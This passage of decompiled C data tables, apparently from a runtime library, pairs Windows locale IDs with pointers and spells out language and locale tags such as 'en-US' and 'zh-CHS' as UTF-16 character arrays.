  (int)(void *)&byte_445aa8, 4100, (int)(void *)&byte_445ab4, 4103, (int)(void *)&byte_445ac0, 4105, (int)(void *)&byte_445acc, 4106, 
  (int)(void *)&byte_445ad8, 4108, (int)(void *)&byte_445ae4, 4122, (int)(void *)&byte_445af0, 4155, (int)(void *)&byte_445afc, 5121, 
  (int)(void *)&byte_445b0c, 5124, (int)(void *)&byte_445b18, 5127, (int)(void *)&byte_445b24, 5129, (int)(void *)&byte_445b30, 5130, 
  (int)(void *)&byte_445b3c, 5132, (int)(void *)&byte_445b48, 5146, (int)(void *)&byte_445b54, 5179, (int)(void *)&byte_445b6c, 6145, 
  (int)(void *)&byte_445b7c, 6153, (int)(void *)&byte_445b88, 6154, (int)(void *)&byte_445b94, 6156, (int)(void *)&byte_445ba0, 6170, 
  (int)(void *)&byte_445bac, 6203, (int)(void *)&byte_445bc4, 7169, (int)(void *)&byte_445bd4, 7177, (int)(void *)&byte_445be0, 7178, 
  (int)(void *)&byte_445bec, 7194, (int)(void *)&byte_445bf8, 7227, (int)(void *)&byte_445c10, 8193, (int)(void *)&byte_445c20, 8201, 
  (int)(void *)&byte_445c2c, 8202, (int)(void *)&byte_445c38, 8251, (int)(void *)&byte_445c44, 9217, (int)(void *)&byte_445c54, 9225, 
  (int)(void *)&byte_445c60, 9226, (int)(void *)&byte_445c6c, 9275, (int)(void *)&byte_445c78, 10241, (int)(void *)&byte_445c88, 10249, 
  (int)(void *)&byte_445c94, 10250, (int)(void *)&byte_445ca0, 11265, (int)(void *)&byte_445cac, 11273, (int)(void *)&byte_445cb8, 11274, 
  (int)(void *)&byte_445cc4, 12289, (int)(void *)&byte_445cd0, 12297, (int)(void *)&byte_445cdc, 12298, (int)(void *)&byte_445ce8, 13313, 
  (int)(void *)&byte_445cf4, 13321, (int)(void *)&byte_445d00, 13322, (int)(void *)&byte_445d0c, 14337, (int)(void *)&byte_445d18, 14346, 
  (int)(void *)&byte_445d24, 15361, (int)(void *)&byte_445d30, 15370, (int)(void *)&byte_445d3c, 16385, (int)(void *)&byte_445d48, 16394, 
  (int)(void *)&byte_445d54, 17418, (int)(void *)&byte_445d60, 18442, (int)(void *)&byte_445d6c, 19466, (int)(void *)&byte_445d78, 20490, 
  (int)(void *)&byte_445d84, 31748, (int)(void *)&byte_445d90, 31770, (int)(void *)&byte_445da0},
  {(char *)&byte_4455b0 + 8},
  {66, (int)(void *)&byte_445508, 44, (int)(void *)&byte_445da8, 113, (int)(void *)&byte_4453a0, 0, (int)(void *)&byte_445db4, 216, 
  (int)(void *)&byte_445dc0, 218, (int)(void *)&byte_445dcc, 177, (int)(void *)&byte_445dd8, 160, (int)(void *)&byte_445de4, 143, 
  (int)(void *)&byte_445df0, 207, (int)(void *)&byte_445dfc, 213, (int)(void *)&byte_445e08, 210, (int)(void *)&byte_445e14, 169, 
  (int)(void *)&byte_445e20, 185, (int)(void *)&byte_445e2c, 196, (int)(void *)&byte_445e38, 220, (int)(void *)&byte_445e44, 67, 
  (int)(void *)&byte_445e50, 204, (int)(void *)&byte_445e5c, 191, (int)(void *)&byte_445e68, 200, (int)(void *)&byte_4454f0, 41, 
  (int)(void *)&byte_445e74, 155, (int)(void *)&byte_445e8c, 107, (int)(void *)&byte_4454b0, 33, (int)(void *)&byte_445ea4, 99, 
  (int)(void *)&byte_4453a8, 1, (int)(void *)&byte_445eb0, 68, (int)(void *)&byte_445ebc, 125, (int)(void *)&byte_445ec8, 183, 
  (int)(void *)&byte_4453b0, 2, (int)(void *)&byte_445ee0, 69, (int)(void *)&byte_4453c8, 4, (int)(void *)&byte_445eec, 71, 
  (int)(void *)&byte_445ef8, 135, (int)(void *)&byte_4453d0, 5, (int)(void *)&byte_445f04, 72, (int)(void *)&byte_4453d8, 6, 
  (int)(void *)&byte_445f10, 162, (int)(void *)&byte_445f1c, 145, (int)(void *)&byte_445f28, 73, (int)(void *)&byte_445f34, 179, 
  (int)(void *)&byte_445f40, 171, (int)(void *)&byte_4455b0, 65, (int)(void *)&byte_445f4c, 139, (int)(void *)&byte_4453e0, 7, 
  (int)(void *)&byte_445f5c, 74, (int)(void *)&byte_4453e8, 8, (int)(void *)&byte_445f68, 163, (int)(void *)&byte_445f74, 205, 
  (int)(void *)&byte_445f80, 172, (int)(void *)&byte_445f8c, 201, (int)(void *)&byte_445f98, 146, (int)(void *)&byte_445fa4, 186, 
  (int)(void *)&byte_445fb0, 197, (int)(void *)&byte_445fbc, 180, (int)(void *)&byte_445fc8, 214, (int)(void *)&byte_445fd4, 208, 
  (int)(void *)&byte_445fe0, 75, (int)(void *)&byte_445fec, 192, (int)(void *)&byte_445ff8, 211, (int)(void *)&byte_4453f0, 9, 
  (int)(void *)&byte_446004, 209, (int)(void *)&byte_446010, 221, (int)(void *)&byte_44601c, 215, (int)(void *)&byte_446028, 202, 
  (int)(void *)&byte_446034, 181, (int)(void *)&byte_446040, 193, (int)(void *)&byte_44604c, 212, (int)(void *)&byte_446058, 164, 
  (int)(void *)&byte_446064, 173, (int)(void *)&byte_446070, 223, (int)(void *)&byte_44607c, 147, (int)(void *)&byte_446088, 224, 
  (int)(void *)&byte_446094, 187, (int)(void *)&byte_4460a0, 206, (int)(void *)&byte_4460ac, 225, (int)(void *)&byte_4460b8, 219, 
  (int)(void *)&byte_4460c4, 222, (int)(void *)&byte_4460d0, 217, (int)(void *)&byte_4460dc, 198, (int)(void *)&byte_4454c0, 35, 
  (int)(void *)&byte_4460e8, 101, (int)(void *)&byte_4454f8, 42, (int)(void *)&byte_4460f4, 108, (int)(void *)&byte_4454d8, 38, 
  (int)(void *)&byte_446100, 104, (int)(void *)&byte_4453f8, 10, (int)(void *)&byte_44610c, 76, (int)(void *)&byte_445518, 46, 
  (int)(void *)&byte_446118, 115, (int)(void *)&byte_445400, 11, (int)(void *)&byte_446124, 148, (int)(void *)&byte_446130, 165, 
  (int)(void *)&byte_44613c, 174, (int)(void *)&byte_446148, 77, (int)(void *)&byte_446154, 182, (int)(void *)&byte_446160, 188, 
  (int)(void *)&byte_445598, 62, (int)(void *)&byte_44616c, 136, (int)(void *)&byte_445560, 55, (int)(void *)&byte_446178, 127, 
  (int)(void *)&byte_445408, 12, (int)(void *)&byte_446184, 78, (int)(void *)&byte_445520, 47, (int)(void *)&byte_446190, 116, 
  (int)(void *)&byte_445468, 24, (int)(void *)&byte_44619c, 175, (int)(void *)&byte_4461a8, 90, (int)(void *)&byte_445410, 13, 
  (int)(void *)&byte_4461b4, 79, (int)(void *)&byte_4454e8, 40, (int)(void *)&byte_4461c0, 106, (int)(void *)&byte_4454a0, 31, 
  (int)(void *)&byte_4461cc, 97, (int)(void *)&byte_445418, 14, (int)(void *)&byte_4461d8, 80, (int)(void *)&byte_445420, 15, 
  (int)(void *)&byte_4461e4, 149, (int)(void *)&byte_4461f0, 81, (int)(void *)&byte_445428, 16, (int)(void *)&byte_4461fc, 82, 
  (int)(void *)&byte_445510, 45, (int)(void *)&byte_446208, 114, (int)(void *)&byte_445530, 49, (int)(void *)&byte_446214, 120, 
  (int)(void *)&byte_445578, 58, (int)(void *)&byte_446220, 130, (int)(void *)&byte_445430, 17, (int)(void *)&byte_4455a0, 63, 
  (int)(void *)&byte_44622c, 137, (int)(void *)&byte_44623c, 83, (int)(void *)&byte_445538, 50, (int)(void *)&byte_446248, 121, 
  (int)(void *)&byte_4454d0, 37, (int)(void *)&byte_446254, 103, (int)(void *)&byte_4454c8, 36, (int)(void *)&byte_446260, 102, 
  (int)(void *)&byte_44626c, 142, (int)(void *)&byte_445500, 43, (int)(void *)&byte_446278, 109, (int)(void *)&byte_446284, 131, 
  (int)(void *)&byte_445590, 61, (int)(void *)&byte_446290, 134, (int)(void *)&byte_445580, 59, (int)(void *)&byte_44629c, 132, 
  (int)(void *)&byte_445528, 48, (int)(void *)&byte_4462a8, 157, (int)(void *)&byte_4462b4, 119, (int)(void *)&byte_4462c0, 117, 
  (int)(void *)&byte_4462cc, 85, (int)(void *)&byte_445438, 18, (int)(void *)&byte_4462d8, 150, (int)(void *)&byte_4462e4, 84, 
  (int)(void *)&byte_4462f0, 151, (int)(void *)&byte_445440, 19, (int)(void *)&byte_4462fc, 141, (int)(void *)&byte_445558, 54, 
  (int)(void *)&byte_446308, 126, (int)(void *)&byte_445448, 20, (int)(void *)&byte_446314, 86, (int)(void *)&byte_445450, 21, 
  (int)(void *)&byte_446320, 87, (int)(void *)&byte_44632c, 152, (int)(void *)&byte_446338, 140, (int)(void *)&byte_446348, 159, 
  (int)(void *)&byte_446358, 168, (int)(void *)&byte_445458, 22, (int)(void *)&byte_446368, 88, (int)(void *)&byte_445460, 23, 
  (int)(void *)&byte_446374, 89, (int)(void *)&byte_445588, 60, (int)(void *)&byte_446380, 133, (int)(void *)&byte_44638c, 167, 
  (int)(void *)&byte_446398, 118, (int)(void *)&byte_4463a4, 156, (int)(void *)&byte_445470, 25, (int)(void *)&byte_4463b0, 91, 
  (int)(void *)&byte_4454b8, 34, (int)(void *)&byte_4463bc, 100, (int)(void *)&byte_4463c8, 190, (int)(void *)&byte_4463d8, 195, 
  (int)(void *)&byte_4463e8, 176, (int)(void *)&byte_4463f8, 184, (int)(void *)&byte_446408, 203, (int)(void *)&byte_446418, 199, 
  (int)(void *)&byte_445478, 26, (int)(void *)&byte_446428, 92, (int)(void *)&byte_445da0, 227, (int)(void *)&byte_446434, 194, 
  (int)(void *)&byte_44644c, 189, (int)(void *)&byte_446464, 166, (int)(void *)&byte_44647c, 153, (int)(void *)&byte_445480, 27, 
  (int)(void *)&byte_446494, 154, (int)(void *)&byte_4464a0, 93, (int)(void *)&byte_445540, 51, (int)(void *)&byte_4464ac, 122, 
  (int)(void *)&byte_4455a8, 64, (int)(void *)&byte_4464b8, 138, (int)(void *)&byte_445568, 56, (int)(void *)&byte_4464c8, 128, 
  (int)(void *)&byte_445570, 57, (int)(void *)&byte_4464d4, 129, (int)(void *)&byte_445488, 28, (int)(void *)&byte_4464e0, 94, 
  (int)(void *)&byte_4464ec, 110, (int)(void *)&byte_445490, 29, (int)(void *)&byte_4464f8, 95, (int)(void *)&byte_445550, 53, 
  (int)(void *)&byte_446504, 124, (int)(void *)&byte_4454a8, 32, (int)(void *)&byte_446510, 98, (int)(void *)&byte_445498, 30, 
  (int)(void *)&byte_44651c, 96, (int)(void *)&byte_445548, 52, (int)(void *)&byte_446528, 158, (int)(void *)&byte_446540, 123, 
  (int)(void *)&byte_4454e0, 39, (int)(void *)&byte_446558, 105, (int)(void *)&byte_446564, 111, (int)(void *)&byte_446570, 3, 
  (int)(void *)&byte_446580, 226, (int)(void *)&byte_446590, 144, (int)(void *)&byte_44659c, 161, (int)(void *)&byte_4465a8, 178, 
  (int)(void *)&byte_4465b4, 170, (int)(void *)&byte_4465c0, 70, (int)(void *)&byte_4465cc, 112},
  {97, 0, 114},
  {98, 0, 103},
  {99, 0, 97, 0, 0, 0, 0, 0, 122, 0, 104, 0, 45, 0, 67, 0, 72, 0, 83},
  {99, 0, 115},
  {100, 0, 97},
  {100, 0, 101},
  {101, 0, 108},
  {101, 0, 110},
  {101, 0, 115},
  {102, 0, 105},
  {102, 0, 114},
  {104, 0, 101},
  {104, 0, 117},
  {105, 0, 115},
  {105, 0, 116},
  {106, 0, 97},
  {107, 0, 111},
  {110, 0, 108},
  {110, 0, 111},
  {112, 0, 108},
  {112, 0, 116},
  {114, 0, 111},
  {114, 0, 117},
  {104, 0, 114},
  {115, 0, 107},
  {115, 0, 113},
  {115, 0, 118},
  {116, 0, 104},
  {116, 0, 114},
  {117, 0, 114},
  {105, 0, 100},
  {117, 0, 107},
  {98, 0, 101},
  {115, 0, 108},
  {101, 0, 116},
  {108, 0, 118},
  {108, 0, 116},
  {102, 0, 97},
  {118, 0, 105},
  {104, 0, 121},
  {97, 0, 122},
  {101, 0, 117},
  {109, 0, 107},
  {97, 0, 102},
  {107, 0, 97},
  {102, 0, 111},
  {104, 0, 105},
  {109, 0, 115},
  {107, 0, 107},
  {107, 0, 121},
  {115, 0, 119},
  {117, 0, 122},
  {116, 0, 116},
  {112, 0, 97},
  {103, 0, 117},
  {116, 0, 97},
  {116, 0, 101},
  {107, 0, 110},
  {109, 0, 114},
  {115, 0, 97},
  {109, 0, 110},
  {103, 0, 108},
  {107, 0, 111, 0, 107},
  {115, 0, 121, 0, 114},
  {100, 0, 105, 0, 118, 0, 0, 0, 0, 0, 0, 0, 97, 0, 114, 0, 45, 0, 83, 0, 65, 0, 0, 0, 98, 0, 103, 0, 45, 0, 66, 0, 71, 0, 0, 0, 99, 0, 97, 0, 
  45, 0, 69, 0, 83},
  {99, 0, 115, 0, 45, 0, 67, 0, 90},
  {100, 0, 97, 0, 45, 0, 68, 0, 75},
  {100, 0, 101, 0, 45, 0, 68, 0, 69},
  {101, 0, 108, 0, 45, 0, 71, 0, 82},
  {102, 0, 105, 0, 45, 0, 70, 0, 73},
  {102, 0, 114, 0, 45, 0, 70, 0, 82},
  {104, 0, 101, 0, 45, 0, 73, 0, 76},
  {104, 0, 117, 0, 45, 0, 72, 0, 85},
  {105, 0, 115, 0, 45, 0, 73, 0, 83},
  {105, 0, 116, 0, 45, 0, 73, 0, 84},
  {110, 0, 108, 0, 45, 0, 78, 0, 76},
  {110, 0, 98, 0, 45, 0, 78, 0, 79},
  {112, 0, 108, 0, 45, 0, 80, 0, 76},
  {112, 0, 116, 0, 45, 0, 66, 0, 82},
  {114, 0, 111, 0, 45, 0, 82, 0, 79},
  {114, 0, 117, 0, 45, 0, 82, 0, 85},
  {104, 0, 114, 0, 45, 0, 72, 0, 82},
  {115, 0, 107, 0, 45, 0, 83, 0, 75},
  {115, 0, 113, 0, 45, 0, 65, 0, 76},
  {115, 0, 118, 0, 45, 0, 83, 0, 69},
  {116, 0, 104, 0, 45, 0, 84, 0, 72},
  {116, 0, 114, 0, 45, 0, 84, 0, 82},
  {117, 0, 114, 0, 45, 0, 80, 0, 75},
  {105, 0, 100, 0, 45, 0, 73, 0, 68},
  {117, 0, 107, 0, 45, 0, 85, 0, 65},
  {98, 0, 101, 0, 45, 0, 66, 0, 89},
  {115, 0, 108, 0, 45, 0, 83, 0, 73},
  {101, 0, 116, 0, 45, 0, 69, 0, 69},
  {108, 0, 118, 0, 45, 0, 76, 0, 86},
  {108, 0, 116, 0, 45, 0, 76, 0, 84},
  {102, 0, 97, 0, 45, 0, 73, 0, 82},
  {118, 0, 105, 0, 45, 0, 86, 0, 78},
  {104, 0, 121, 0, 45, 0, 65, 0, 77},
  {97, 0, 122, 0, 45, 0, 65, 0, 90, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {101, 0, 117, 0, 45, 0, 69, 0, 83},
  {109, 0, 107, 0, 45, 0, 77, 0, 75},
  {116, 0, 110, 0, 45, 0, 90, 0, 65},
  {120, 0, 104, 0, 45, 0, 90, 0, 65},
  {122, 0, 117, 0, 45, 0, 90, 0, 65},
  {97, 0, 102, 0, 45, 0, 90, 0, 65},
  {107, 0, 97, 0, 45, 0, 71, 0, 69},
  {102, 0, 111, 0, 45, 0, 70, 0, 79},
  {104, 0, 105, 0, 45, 0, 73, 0, 78},
  {109, 0, 116, 0, 45, 0, 77, 0, 84},
  {115, 0, 101, 0, 45, 0, 78, 0, 79},
  {109, 0, 115, 0, 45, 0, 77, 0, 89},
  {107, 0, 107, 0, 45, 0, 75, 0, 90},
  {107, 0, 121, 0, 45, 0, 75, 0, 71},
  {115, 0, 119, 0, 45, 0, 75, 0, 69},
  {117, 0, 122, 0, 45, 0, 85, 0, 90, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {116, 0, 116, 0, 45, 0, 82, 0, 85},
  {98, 0, 110, 0, 45, 0, 73, 0, 78},
  {112, 0, 97, 0, 45, 0, 73, 0, 78},
  {103, 0, 117, 0, 45, 0, 73, 0, 78},
  {116, 0, 97, 0, 45, 0, 73, 0, 78},
  {116, 0, 101, 0, 45, 0, 73, 0, 78},
  {107, 0, 110, 0, 45, 0, 73, 0, 78},
  {109, 0, 108, 0, 45, 0, 73, 0, 78},
  {109, 0, 114, 0, 45, 0, 73, 0, 78},
  {115, 0, 97, 0, 45, 0, 73, 0, 78},
  {109, 0, 110, 0, 45, 0, 77, 0, 78},
  {99, 0, 121, 0, 45, 0, 71, 0, 66},
  {103, 0, 108, 0, 45, 0, 69, 0, 83},
  {107, 0, 111, 0, 107, 0, 45, 0, 73, 0, 78},
  {115, 0, 121, 0, 114, 0, 45, 0, 83, 0, 89},
  {100, 0, 105, 0, 118, 0, 45, 0, 77, 0, 86},
  {113, 0, 117, 0, 122, 0, 45, 0, 66, 0, 79},
  {110, 0, 115, 0, 45, 0, 90, 0, 65},
  {109, 0, 105, 0, 45, 0, 78, 0, 90},
  {97, 0, 114, 0, 45, 0, 73, 0, 81},
  {100, 0, 101, 0, 45, 0, 67, 0, 72},
  {101, 0, 110, 0, 45, 0, 71, 0, 66},
  {101, 0, 115, 0, 45, 0, 77, 0, 88},
  {102, 0, 114, 0, 45, 0, 66, 0, 69},
  {105, 0, 116, 0, 45, 0, 67, 0, 72},
  {110, 0, 108, 0, 45, 0, 66, 0, 69},
  {110, 0, 110, 0, 45, 0, 78, 0, 79},
  {112, 0, 116, 0, 45, 0, 80, 0, 84},
  {115, 0, 114, 0, 45, 0, 83, 0, 80, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {115, 0, 118, 0, 45, 0, 70, 0, 73},
  {97, 0, 122, 0, 45, 0, 65, 0, 90, 0, 45, 0, 67, 0, 121, 0, 114, 0, 108},
  {115, 0, 101, 0, 45, 0, 83, 0, 69},
  {109, 0, 115, 0, 45, 0, 66, 0, 78},
  {117, 0, 122, 0, 45, 0, 85, 0, 90, 0, 45, 0, 67, 0, 121, 0, 114, 0, 108},
  {113, 0, 117, 0, 122, 0, 45, 0, 69, 0, 67},
  {97, 0, 114, 0, 45, 0, 69, 0, 71},
  {122, 0, 104, 0, 45, 0, 72, 0, 75},
  {100, 0, 101, 0, 45, 0, 65, 0, 84},
  {101, 0, 110, 0, 45, 0, 65, 0, 85},
  {101, 0, 115, 0, 45, 0, 69, 0, 83},
  {102, 0, 114, 0, 45, 0, 67, 0, 65},
  {115, 0, 114, 0, 45, 0, 83, 0, 80, 0, 45, 0, 67, 0, 121, 0, 114, 0, 108},
  {115, 0, 101, 0, 45, 0, 70, 0, 73},
  {113, 0, 117, 0, 122, 0, 45, 0, 80, 0, 69},
  {97, 0, 114, 0, 45, 0, 76, 0, 89},
  {122, 0, 104, 0, 45, 0, 83, 0, 71},
  {100, 0, 101, 0, 45, 0, 76, 0, 85},
  {101, 0, 110, 0, 45, 0, 67, 0, 65},
  {101, 0, 115, 0, 45, 0, 71, 0, 84},
  {102, 0, 114, 0, 45, 0, 67, 0, 72},
  {104, 0, 114, 0, 45, 0, 66, 0, 65},
  {115, 0, 109, 0, 106, 0, 45, 0, 78, 0, 79},
  {97, 0, 114, 0, 45, 0, 68, 0, 90},
  {122, 0, 104, 0, 45, 0, 77, 0, 79},
  {100, 0, 101, 0, 45, 0, 76, 0, 73},
  {101, 0, 110, 0, 45, 0, 78, 0, 90},
  {101, 0, 115, 0, 45, 0, 67, 0, 82},
  {102, 0, 114, 0, 45, 0, 76, 0, 85},
  {98, 0, 115, 0, 45, 0, 66, 0, 65, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {115, 0, 109, 0, 106, 0, 45, 0, 83, 0, 69},
  {97, 0, 114, 0, 45, 0, 77, 0, 65},
  {101, 0, 110, 0, 45, 0, 73, 0, 69},
  {101, 0, 115, 0, 45, 0, 80, 0, 65},
  {102, 0, 114, 0, 45, 0, 77, 0, 67},
  {115, 0, 114, 0, 45, 0, 66, 0, 65, 0, 45, 0, 76, 0, 97, 0, 116, 0, 110},
  {115, 0, 109, 0, 97, 0, 45, 0, 78, 0, 79},
  {97, 0, 114, 0, 45, 0, 84, 0, 78},
  {101, 0, 110, 0, 45, 0, 90, 0, 65},
  {101, 0, 115, 0, 45, 0, 68, 0, 79},
  {115, 0, 114, 0, 45, 0, 66, 0, 65, 0, 45, 0, 67, 0, 121, 0, 114, 0, 108},
  {115, 0, 109, 0, 97, 0, 45, 0, 83, 0, 69},
  {97, 0, 114, 0, 45, 0, 79, 0, 77},
  {101, 0, 110, 0, 45, 0, 74, 0, 77},
  {101, 0, 115, 0, 45, 0, 86, 0, 69},
  {115, 0, 109, 0, 115, 0, 45, 0, 70, 0, 73},
  {97, 0, 114, 0, 45, 0, 89, 0, 69},
  {101, 0, 110, 0, 45, 0, 67, 0, 66},
  {101, 0, 115, 0, 45, 0, 67, 0, 79},
  {115, 0, 109, 0, 110, 0, 45, 0, 70, 0, 73},
  {97, 0, 114, 0, 45, 0, 83, 0, 89},
  {101, 0, 110, 0, 45, 0, 66, 0, 90},
  {101, 0, 115, 0, 45, 0, 80, 0, 69},
  {97, 0, 114, 0, 45, 0, 74, 0, 79},
  {101, 0, 110, 0, 45, 0, 84, 0, 84},
  {101, 0, 115, 0, 45, 0, 65, 0, 82},
  {97, 0, 114, 0, 45, 0, 76, 0, 66},
  {101, 0, 110, 0, 45, 0, 90, 0, 87},
  {101, 0, 115, 0, 45, 0, 69, 0, 67},
  {97, 0, 114, 0, 45, 0, 75, 0, 87},
  {101, 0, 110, 0, 45, 0, 80, 0, 72},
  {101, 0, 115, 0, 45, 0, 67, 0, 76},
  {97, 0, 114, 0, 45, 0, 65, 0, 69},
  {101, 0, 115, 0, 45, 0, 85, 0, 89},
  {97, 0, 114, 0, 45, 0, 66, 0, 72},
  {101, 0, 115, 0, 45, 0, 80, 0, 89},
  {97, 0, 114, 0, 45, 0, 81, 0, 65},
  {101, 0, 115, 0, 45, 0, 66, 0, 79},
  {101, 0, 115, 0, 45, 0, 83, 0, 86},
  {101, 0, 115, 0, 45, 0, 72, 0, 78},
  {101, 0, 115, 0, 45, 0, 78, 0, 73},
  {101, 0, 115, 0, 45, 0, 80, 0, 82},
  {122, 0, 104, 0, 45, 0, 67, 0, 72, 0, 84},
  {115, 0, 114},
  {97, 0, 102, 0, 45, 0, 122, 0, 97},
  {97, 0, 114, 0, 45, 0, 97, 0, 101},
  {97, 0, 114, 0, 45, 0, 98, 0, 104},
  {97, 0, 114, 0, 45, 0, 100, 0, 122},
  {97, 0, 114, 0, 45, 0, 101, 0, 103},
  {97, 0, 114, 0, 45, 0, 105, 0, 113},
  {97, 0, 114, 0, 45, 0, 106, 0, 111},
  {97, 0, 114, 0, 45, 0, 107, 0, 119},
  {97, 0, 114, 0, 45, 0, 108, 0, 98},
  {97, 0, 114, 0, 45, 0, 108, 0, 121},
  {97, 0, 114, 0, 45, 0, 109, 0, 97},
  {97, 0, 114, 0, 45, 0, 111, 0, 109},
  {97, 0, 114, 0, 45, 0, 113, 0, 97},
  {97, 0, 114, 0, 45, 0, 115, 0, 97},
  {97, 0, 114, 0, 45, 0, 115, 0, 121},
  {97, 0, 114, 0, 45, 0, 116, 0, 110},
  {97, 0, 114, 0, 45, 0, 121, 0, 101},
  {97, 0, 122, 0, 45, 0, 97, 0, 122, 0, 45, 0, 99, 0, 121, 0, 114, 0, 108},
  {97, 0, 122, 0, 45, 0, 97, 0, 122, 0, 45, 0, 108, 0, 97, 0, 116, 0, 110},
  {98, 0, 101, 0, 45, 0, 98, 0, 121},
  {98, 0, 103, 0, 45, 0, 98, 0, 103},
  {98, 0, 110, 0, 45, 0, 105, 0, 110},
  {98, 0, 115, 0, 45, 0, 98, 0, 97, 0, 45, 0, 108, 0, 97, 0, 116, 0, 110},
  {99, 0, 97, 0, 45, 0, 101, 0, 115},
  {99, 0, 115, 0, 45, 0, 99, 0, 122},
  {99, 0, 121, 0, 45, 0, 103, 0, 98},
  {100, 0, 97, 0, 45, 0, 100, 0, 107},
  {100, 0, 101, 0, 45, 0, 97, 0, 116},
  {100, 0, 101, 0, 45, 0, 99, 0, 104},
  {100, 0, 101, 0, 45, 0, 100, 0, 101},
  {100, 0, 101, 0, 45, 0, 108, 0, 105},
  {100, 0, 101, 0, 45, 0, 108, 0, 117},
  {100, 0, 105, 0, 118, 0, 45, 0, 109, 0, 118},
  {101, 0, 108, 0, 45, 0, 103, 0, 114},
  {101, 0, 110, 0, 45, 0, 97, 0, 117},
  {101, 0, 110, 0, 45, 0, 98, 0, 122},
  {101, 0, 110, 0, 45, 0, 99, 0, 97},
  {101, 0, 110, 0, 45, 0, 99, 0, 98},
  {101, 0, 110, 0, 45, 0, 103, 0, 98},
  {101, 0, 110, 0, 45, 0, 105, 0, 101},
  {101, 0, 110, 0, 45, 0, 106, 0, 109},
  {101, 0, 110, 0, 45, 0, 110, 0, 122},
  {101, 0, 110, 0, 45, 0, 112, 0, 104},
  {101, 0, 110, 0, 45, 0, 116, 0, 116},
  {101, 0, 110, 0, 45, 0, 117, 0, 115},
  {101, 0, 110, 0, 45, 0, 122, 0, 97},
  {101, 0, 110, 0, 45, 0, 122, 0, 119},
  {101, 0, 115, 0, 45, 0, 97, 0, 114},
  {101, 0, 115, 0, 45, 0, 98, 0, 111},
  {101, 0, 115, 0, 45, 0, 99, 0, 108},
  {101, 0, 115, 0, 45, 0, 99, 0, 111},
  {101, 0, 115, 0, 45, 0, 99, 0, 114},
  {101, 0, 115, 0, 45, 0, 100, 0, 111},
  {101, 0, 115, 0, 45, 0, 101, 0, 99},
  {101, 0, 115, 0, 45, 0, 101, 0, 115},
  {101, 0, 115, 0, 45, 0, 103, 0, 116},
  {101, 0, 115, 0, 45, 0, 104, 0, 110},
  {101, 0, 115, 0, 45, 0, 109, 0, 120},
  {101, 0, 115, 0, 45, 0, 110, 0, 105},
  {101, 0, 115, 0, 45, 0, 112, 0, 97},
  {101, 0, 115, 0, 45, 0, 112, 0, 101},
  {101, 0, 115, 0, 45, 0, 112, 0, 114},
  {101, 0, 115, 0, 45, 0, 112, 0, 121},
  {101, 0, 115, 0, 45, 0, 115, 0, 118},
  {101, 0, 115, 0, 45, 0, 117, 0, 121},
  {101, 0, 115, 0, 45, 0, 118, 0, 101},
  {101, 0, 116, 0, 45, 0, 101, 0, 101},
  {101, 0, 117, 0, 45, 0, 101, 0, 115},
  {102, 0, 97, 0, 45, 0, 105, 0, 114},
  {102, 0, 105, 0, 45, 0, 102, 0, 105},
  {102, 0, 111, 0, 45, 0, 102, 0, 111},
  {102, 0, 114, 0, 45, 0, 98, 0, 101},
  {102, 0, 114, 0, 45, 0, 99, 0, 97},
  {102, 0, 114, 0, 45, 0, 99, 0, 104},
  {102, 0, 114, 0, 45, 0, 102, 0, 114},
  {102, 0, 114, 0, 45, 0, 108, 0, 117},
  {102, 0, 114, 0, 45, 0, 109, 0, 99},
  {103, 0, 108, 0, 45, 0, 101, 0, 115},
  {103, 0, 117, 0, 45, 0, 105, 0, 110},
  {104, 0, 101, 0, 45, 0, 105, 0, 108},
  {104, 0, 105, 0, 45, 0, 105, 0, 110},
  {104, 0, 114, 0, 45, 0, 98, 0, 97},
  {104, 0, 114, 0, 45, 0, 104, 0, 114},
  {104, 0, 117, 0, 45, 0, 104, 0, 117},
  {104, 0, 121, 0, 45, 0, 97, 0, 109},
  {105, 0, 100, 0, 45, 0, 105, 0, 100},
  {105, 0, 115, 0, 45, 0, 105, 0, 115},
  {105, 0, 116, 0, 45, 0, 99, 0, 104},
  {105, 0, 116, 0, 45, 0, 105, 0, 116},
  {106, 0, 97, 0, 45, 0, 106, 0, 112},
  {107, 0, 97, 0, 45, 0, 103, 0, 101},
  {107, 0, 107, 0, 45, 0, 107, 0, 122},
  {107, 0, 110, 0, 45, 0, 105, 0, 110},
  {107, 0, 111, 0, 107, 0, 45, 0, 105, 0, 110},
  {107, 0, 111, 0, 45, 0, 107, 0, 114},
  {107, 0, 121, 0, 45, 0, 107, 0, 103},
  {108, 0, 116, 0, 45, 0, 108, 0, 116},
  {108, 0, 118, 0, 45, 0, 108, 0, 118},
  {109, 0, 105, 0, 45, 0, 110, 0, 122},
  {109, 0, 107, 0, 45, 0, 109, 0, 107},
  {109, 0, 108, 0, 45, 0, 105, 0, 110},
  {109, 0, 110, 0, 45, 0, 109, 0, 110},
  {109, 0, 114, 0, 45, 0, 105, 0, 110},
  {109, 0, 115, 0, 45, 0, 98, 0, 110},
  {109, 0, 115, 0, 45, 0, 109, 0, 121},
  {109, 0, 116, 0, 45, 0, 109, 0, 116},
  {110, 0, 98, 0, 45, 0, 110, 0, 111},
  {110, 0, 108, 0, 45, 0, 98, 0, 101},
  {110, 0, 108, 0, 45, 0, 110, 0, 108},
  {110, 0, 110, 0, 45, 0, 110, 0, 111},
  {110, 0, 115, 0, 45, 0, 122, 0, 97},
  {112, 0, 97, 0, 45, 0, 105, 0, 110},
  {112, 0, 108, 0, 45, 0, 112, 0, 108},
  {112, 0, 116, 0, 45, 0, 98, 0, 114},
  {112, 0, 116, 0, 45, 0, 112, 0, 116},
  {113, 0, 117, 0, 122, 0, 45, 0, 98, 0, 111},
  {113, 0, 117, 0, 122, 0, 45, 0, 101, 0, 99},
  {113, 0, 117, 0, 122, 0, 45, 0, 112, 0, 101},
  {114, 0, 111, 0, 45, 0, 114, 0, 111},
  {114, 0, 117, 0, 45, 0, 114, 0, 117},
  {115, 0, 97, 0, 45, 0, 105, 0, 110},
  {115, 0, 101, 0, 45, 0, 102, 0, 105},
  {115, 0, 101, 0, 45, 0, 110, 0, 111},
  {115, 0, 101, 0, 45, 0, 115, 0, 101},
  {115, 0, 107, 0, 45, 0, 115, 0, 107},
  {115, 0, 108, 0, 45, 0, 115, 0, 105},
  {115, 0, 109, 0, 97, 0, 45, 0, 110, 0, 111},
  {115, 0, 109, 0, 97, 0, 45, 0, 115, 0, 101},
